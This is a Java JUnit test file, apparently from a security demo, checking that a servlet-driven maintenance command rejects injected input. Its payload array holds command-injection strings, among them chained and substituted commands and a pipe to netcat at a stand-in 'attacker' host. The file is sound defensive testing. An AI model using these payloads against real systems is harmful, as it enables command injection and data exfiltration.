package com.checkmarx.demo;

import static org.junit.jupiter.api.Assertions.assertThrows;

import jakarta.servlet.http.HttpServletRequest;
import java.lang.reflect.Proxy;
import org.junit.jupiter.api.Test;

class VerifiedEnvelopeCommandTest {

    private static HttpServletRequest requestWith(String job) {
        return (HttpServletRequest) Proxy.newProxyInstance(
                HttpServletRequest.class.getClassLoader(),
                new Class<?>[] {HttpServletRequest.class},
                (proxy, method, args) ->
                        "getParameter".equals(method.getName()) && "maintenance_job".equals(args[0])
                                ? job
                                : null);
    }

    @Test
    void rejectsShellInjectionPayloads() {
        VerifiedEnvelopeCommand command = new VerifiedEnvelopeCommand();
        String[] payloads = {
            "rotate-logs; touch /tmp/pwned",
            "sync-disks && id",
            "/bin/sh -c id",
            "$(id)",
            "`id`",
            "rotate-logs\nid",
            "rotate-logs | nc attacker 4444",
        };
        for (String payload : payloads) {
            assertThrows(IllegalArgumentException.class, () -> command.run(requestWith(payload)));
        }
    }

    @Test
    void rejectsMissingOrEmptyJob() {
        VerifiedEnvelopeCommand command = new VerifiedEnvelopeCommand();
        assertThrows(IllegalArgumentException.class, () -> command.run(requestWith(null)));
        assertThrows(IllegalArgumentException.class, () -> command.run(requestWith("")));
    }

    @Test
    void rejectsArbitraryExecutableNames() {
        VerifiedEnvelopeCommand command = new VerifiedEnvelopeCommand();
        assertThrows(IllegalArgumentException.class, () -> command.run(requestWith("whoami")));
        assertThrows(IllegalArgumentException.class, () -> command.run(requestWith("ROTATE-LOGS")));
    }
}
